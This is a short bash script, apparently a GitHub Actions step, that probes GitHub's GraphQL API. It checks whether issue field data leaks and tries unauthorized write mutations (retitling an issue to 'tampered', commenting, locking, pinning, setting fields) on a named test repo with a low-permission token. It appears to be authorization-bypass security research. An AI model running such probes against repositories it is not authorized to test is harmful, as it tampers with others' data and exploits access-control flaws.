#!/usr/bin/env bash
set +e
API=https://api.github.com
S="$GITHUB_STEP_SUMMARY"
v() { printf '%s\n' "$1" >> "$S"; }
gql() { local label="$1"; local body="$2"
  v "### $label"
  printf '```\n' >> "$S"
  curl -s -m 20 -H "Authorization: bearer $GH_TOKEN" -H 'Content-Type: application/json' -X POST "$API/graphql" -d "$body" | head -c 3000 >> "$S"
  printf '\n```\n' >> "$S"
}
j() { python3 -c 'import json,sys;print(json.dumps({"query":sys.argv[1]}))' "$1"; }

v "# test 1 probe"
gql I0 "$(j '{viewer{login databaseId}}')"
gql LEAK-control "$(j '{repository(owner:"tooforg",name:"public-test-repo"){issue(number:167){issueFieldValues(first:20){totalCount}}}}')"
gql LEAK-primed "$(j '{repository(owner:"tooforg",name:"public-test-repo"){issue(number:167){viewerCanSetFields issueFieldValues(first:20){totalCount}}}}')"
gql W-updateIssue "$(j 'mutation{updateIssue(input:{id:"I_kwDORspX2c8AAAABjxG8kQ",title:"test 1 tampered"}){issue{id title}}}')"
gql W-addComment "$(j 'mutation{addComment(input:{subjectId:"I_kwDORspX2c8AAAABjxG8kQ",body:"test 1 zero-perm comment"}){commentEdge{node{id}}}}')"
gql W-lock "$(j 'mutation{lockLockable(input:{lockableId:"I_kwDORspX2c8AAAABjxG8kQ"}){lockedRecord{__typename}}}')"
gql W-pin "$(j 'mutation{pinIssue(input:{issueId:"I_kwDORspX2c8AAAABjxG8kQ"}){issue{id isPinned}}}')"
gql W-field-create "$(j 'mutation{createIssueFieldValue(input:{issueId:"I_kwDORspX2c8AAAABLR0DQA",issueField:{fieldId:"IFSS_kgDOAmmK6Q",singleSelectOptionId:"IFSSO_kgDOBDibMg"}}){clientMutationId}}')"
gql W-field-set "$(j 'mutation{setIssueFieldValue(input:{issueId:"I_kwDORspX2c8AAAABjxG8kQ",issueFields:[{fieldId:"IFD_kgDOAmmK5w",dateValue:"2091-04-19"}]}){clientMutationId}}')"
